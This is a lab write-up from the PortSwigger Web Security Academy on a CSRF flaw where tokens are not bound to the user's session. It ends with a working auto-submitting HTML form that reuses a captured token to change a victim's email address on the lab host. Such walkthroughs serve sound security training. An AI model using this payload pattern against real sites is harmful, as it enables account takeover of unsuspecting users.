---
title: "CSRF with Token not Tied to the Session | PortSwigger"
description: >-
  CSRF with Token not Tied to the Session notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: repeat
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CSRF with Token not Tied to the Session

### CSRF Where Token Is Not Tied to User Session

{% embed URL="https://portswigger.net/web-security/CSRF/bypassing-token-validation/lab-token-not-tied-to-user-session" %}

#### Lab Objective

Change the victim's email address via a CSRF attack. The application uses CSRF tokens, but they are **not linked to the user session**.

#### Observations

Each CSRF token is **valid only once**.

<figure><img src="../../.gitbook/assets/{65FB9241-4579-4E37-8EA5-AA2EF11B897A}.png" alt=""><figcaption></figcaption></figure>

* The tokens **are not associated with the session**: a token obtained with user  A  can be used to target  B.

<figure><img src="../../.gitbook/assets/{AB04E45C-F9F7-426F-96AD-48EB82B231A1}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{753795FD-AF32-422B-92CC-D7BB501B017D}.png" alt=""><figcaption></figcaption></figure>

#### Operational Strategy

1. **Retrieve a new CSRF token** without using it (intercept a new request to get a still-valid token).
2. **Host a malicious form** on the exploit server that sends a POST request to change the email address by reusing **this token**.
3. When the victim visits the trapped page, the form automatically sends and **modifies their email address**.

```html
<form class="login-form" name="change-email-form" action="https://0abb002803dad06d8096038d003a0088.web-security-academy.net/my-account/change-email" method="POST">
          <input required="" type="email" name="email" value="hacked@byjordan.com">
           <input required="" type="hidden" name="csrf" value="LMds3vzdHoalpvvZ6EHmKpg2M00olc4A">
  </form>

<script>
   document.forms[0].submit();
</script>
```
